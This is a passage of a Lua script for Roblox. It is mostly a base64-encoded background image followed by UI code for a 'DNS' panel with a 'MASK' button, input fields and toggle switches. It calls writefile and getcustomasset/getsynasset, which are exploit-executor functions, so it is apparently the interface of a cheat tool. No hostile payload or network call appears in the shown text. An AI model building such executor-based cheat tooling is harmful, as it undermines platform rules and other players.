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"
	pcall(function()
		local getAsset = getcustomasset or getsynasset
		if type(writefile) == "function" and type(getAsset) == "function" then
			writefile("resselmy_dns_bg.jpg", b64decode(BG_B64))
			cardBg.Image = getAsset("resselmy_dns_bg.jpg")
			cardBg.ImageTransparency = 0.25
			cardBg.ImageColor3 = Color3.fromRGB(150, 118, 118) -- dimmed + slightly red so the text stays readable
		end
	end)
	BG_B64 = nil
end

-- header
local header = make("Frame", { Name = "Header", Size = UDim2.new(1, 0, 0, HEADER_H), BackgroundTransparency = 1, ZIndex = 2, Parent = card })

local function chipLabel(btn, text)
	return make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = text, TextColor3 = L.textDim, TextSize = 11, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 6, Parent = btn, _font = FONT.bold })
end
local function headerChip(xOffset, w, label)
	local b = make("TextButton", { AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, xOffset, 0, 34), Size = UDim2.new(0, w, 0, 30), BackgroundColor3 = L.ctrl, Text = "", ZIndex = 4, Parent = header })
	surface(b, R_CTRL, L.ctrlHi, L.ctrl, L.hair, 0.4)
	if label and label ~= "" then chipLabel(b, label) end
	pressFeedback(b, scaleOf(b), { hover = 1.06 })
	return b
end
local minBtn = make("TextButton", { AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0, 176, 0, 35), Size = UDim2.new(0, 180, 0, 60), BackgroundTransparency = 1, Text = "", ZIndex = 4, Parent = header })
make("ImageLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Image = MINI.logo, ScaleType = Enum.ScaleType.Fit, Visible = (MINI.logo ~= ""), Active = false, ZIndex = 5, Parent = minBtn })
make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "DNS", TextColor3 = L.text, TextSize = 24, Visible = (MINI.logo == ""), ZIndex = 5, Parent = minBtn, _font = FONT.display })
local streamBtn = make("TextButton", { AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.new(0, PADDING, 0, 34), Size = UDim2.new(0, 62, 0, 30), BackgroundColor3 = L.ctrl, Text = "", ZIndex = 4, Parent = header })
surface(streamBtn, R_CTRL, L.ctrlHi, L.ctrl, L.hair, 0.4)
local streamLabel = chipLabel(streamBtn, "MASK")
pressFeedback(streamBtn, scaleOf(streamBtn), { hover = 1.06 })
local streamBtnSt = streamBtn:FindFirstChildWhichIsA("UIStroke")

-- body
local body = make("Frame", { Name = "Body", Position = UDim2.new(0, 0, 0, HEADER_H), Size = UDim2.new(1, 0, 1, -HEADER_H), BackgroundTransparency = 1, ZIndex = 2, Parent = card })
make("UIPadding", { PaddingTop = UDim.new(0, 2), PaddingBottom = UDim.new(0, PADDING), PaddingLeft = UDim.new(0, PADDING), PaddingRight = UDim.new(0, PADDING), Parent = body })
local bodyLayout = make("UIListLayout", { FillDirection = Enum.FillDirection.Vertical, SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, GAP), Parent = body })

local function sectionLabel(text, order)
	return make("TextLabel", { Size = UDim2.new(1, 0, 0, SEC_H), BackgroundTransparency = 1, Text = text, TextColor3 = L.accent, TextSize = 11, TextXAlignment = Enum.TextXAlignment.Left, LayoutOrder = order, ZIndex = 3, Parent = body, _font = FONT.heavy })
end

----------------------------------------------------------------------
-- 9 · components
----------------------------------------------------------------------

local function fieldWell(parent, props)
	local w = make("Frame", { BackgroundColor3 = L.field, ZIndex = (props.z or 4), Parent = parent, Size = props.size, Position = props.pos })
	corner(w, R_FIELD)
	local st = stroke(w, L.fieldStroke, 0, 1)
	local box = make("TextBox", { Position = UDim2.new(0, 10, 0, 0), Size = UDim2.new(1, -(16 + (props.unitW or 0)), 1, 0), BackgroundTransparency = 1, Text = "", PlaceholderText = props.placeholder or "", TextColor3 = L.text, PlaceholderColor3 = L.textMuted, TextSize = props.textSize or 14, TextXAlignment = Enum.TextXAlignment.Left, TextYAlignment = Enum.TextYAlignment.Center, ClearTextOnFocus = false, ZIndex = (props.z or 4) + 2, Parent = w, _font = props.mono and FONT.numBold or FONT.bold })
	if props.unit then
		make("TextLabel", { AnchorPoint = Vector2.new(1, 0), Position = UDim2.new(1, -10, 0, 0), Size = UDim2.new(0, props.unitW or 14, 1, 0), BackgroundTransparency = 1, Text = props.unit, TextColor3 = L.textMuted, TextSize = 11, TextXAlignment = Enum.TextXAlignment.Right, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = (props.z or 4) + 2, Parent = w, _font = FONT.bold })
	end
	box.Focused:Connect(function() strokeTo(st, L.accent, 0, "snappy") end)
	box.FocusLost:Connect(function() strokeTo(st, L.fieldStroke, 0, "snappy") end)
	return { frame = w, box = box, stroke = st }
end

-- flat switch row: label left, 36x20 switch right. returns { set = fn(on, animate) }
local function switchRow(parent, yOffset, labelText, initial, onClick)
	local row = make("Frame", { Position = UDim2.new(0, 0, 0, yOffset), Size = UDim2.new(1, 0, 0, 34), BackgroundTransparency = 1, ZIndex = 4, Parent = parent })
	local hit = make("TextButton", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "", ZIndex = 4, Parent = row })
	local lbl = make("TextLabel", { Position = UDim2.new(0, 2, 0, 0), Size = UDim2.new(1, -(SW_W + 12), 1, 0), BackgroundTransparency = 1, Text = labelText, TextColor3 = L.text, TextSize = 13, TextXAlignment = Enum.TextXAlignment.Left, TextYAlignment = Enum.TextYAlignment.Center, TextTruncate = Enum.TextTruncate.AtEnd, ZIndex = 5, Parent = row, _font = FONT.med })
	local sw = make("TextButton", { AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -2, 0.5, 0), Size = UDim2.fromOffset(SW_W, SW_H), BackgroundColor3 = L.track, Text = "", ZIndex = 5, Parent = row })
	corner(sw, R_FULL)
	local knob = make("Frame", { Name = "Knob", AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.new(0, 2, 0.5, 0), Size = UDim2.fromOffset(KNOB_D, KNOB_D), BackgroundColor3 = L.knobOff, Active = false, ZIndex = 6, Parent = sw })
	corner(knob, R_FULL)
	local swScale = scaleOf(sw)
	local state = initial == true
	local function render(animate)
		local swGoal = { BackgroundColor3 = state and L.accent or L.track }
		local knobGoal = { Position = state and UDim2.new(1, -(KNOB_D + 2), 0.5, 0) or UDim2.new(0, 2, 0.5, 0), BackgroundColor3 = state and L.knobOn or L.knobOff }
		lbl.TextColor3 = state and L.text or L.textDim
		if animate then spring(sw, "snappy", swGoal) spring(knob, "bouncy", knobGoal)
